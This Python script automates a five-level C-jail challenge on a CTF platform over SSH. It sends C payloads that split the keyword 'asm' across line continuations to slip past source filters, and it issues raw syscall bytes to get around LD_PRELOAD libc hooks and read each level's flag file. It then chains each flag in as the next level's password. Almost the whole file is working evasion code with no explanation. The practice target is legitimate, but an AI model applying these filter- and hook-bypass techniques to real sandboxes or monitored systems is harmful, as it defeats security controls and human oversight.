#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")

LEVELS = [
    (1, 10228, "level1", "level1"),
    (2, 10229, "level2", None),
    (3, 10230, "level3", None),
    (4, 10257, "level4", None),
    (5, 10258, "level5", None),
]


def recv_all(chan, wait=0.8, limit=250000):
    end = time.time() + wait
    data = b""
    while time.time() < end and len(data) < limit:
        if chan.recv_ready():
            data += chan.recv(8192)
            end = time.time() + wait
        else:
            time.sleep(0.04)
    return data.decode("utf-8", "replace")


def connect(user, password, port):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        banner_timeout=20,
        auth_timeout=20,
    )
    chan = client.invoke_shell(width=180, height=80)
    chan.settimeout(4)
    return client, chan, recv_all(chan, 1.2)


def c_array(s):
    return "{" + ",".join(str(x) for x in s.encode()) + ",0}"


def payload_for(level, nonce):
    flag_path = f"/home/level{level}/flag.txt"
    # Avoids source filters and LD_PRELOAD libc hooks: `asm` is spliced,
    # and the syscall instruction is emitted as raw bytes.
    return (
        f'char p[]={c_array(flag_path)};\n'
        f'printf("NONCE:{nonce}\\\\n");\n'
        "char b[128];\n"
        'register long a __as\\\nm__("rax")=2;\n'
        'register long d __as\\\nm__("rdi")=(long)p;\n'
        'register long s __as\\\nm__("rsi")=0;\n'
        'register long q __as\\\nm__("rdx")=0;\n'
        '__as\\\nm__ volatile(".byte 15,5":"+a"(a):"D"(d),"S"(s),"d"(q):"rcx","r11","memory");\n'
        "long fd=a;\n"
        "a=0; d=fd; s=(long)b; q=127;\n"
        '__as\\\nm__ volatile(".byte 15,5":"+a"(a):"D"(d),"S"(s),"d"(q):"rcx","r11","memory");\n'
        "long n=a;\n"
        "if(n>0){b[n]=0; a=1; d=1; s=(long)b; q=n; "
        '__as\\\nm__ volatile(".byte 15,5":"+a"(a):"D"(d),"S"(s),"d"(q):"rcx","r11","memory");}\n'
    )


def run_level(level, port, user, password, nonce):
    client, chan, banner = connect(user, password, port)
    payload = payload_for(level, nonce)
    text = banner
    for line in payload.splitlines():
        chan.send(line + "\n")
        text += recv_all(chan, 0.12)
    chan.send("DONE\n")
    text += recv_all(chan, 3.0)
    client.close()
    flags = FLAG_RE.findall(text)
    return (flags[-1] if flags else None), text


def main():
    nonce = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("VERIFY_NONCE", f"cjail5-{int(time.time())}")
    password = None
    all_ok = True
    for level, port, user, configured in LEVELS:
        if configured is not None:
            password = configured
        if not password:
            print(f"missing password before level{level}", file=sys.stderr)
            return 2
        print(f"=== level{level} {user}@{HOST}:{port} ===")
        flag, text = run_level(level, port, user, password, f"{nonce}-L{level}")
        print(text)
        if not flag:
            print(f"NO_LEVEL{level}_FLAG")
            all_ok = False
            break
        print(f"LEVEL{level}_FLAG={flag}")
        password = flag
    return 0 if all_ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
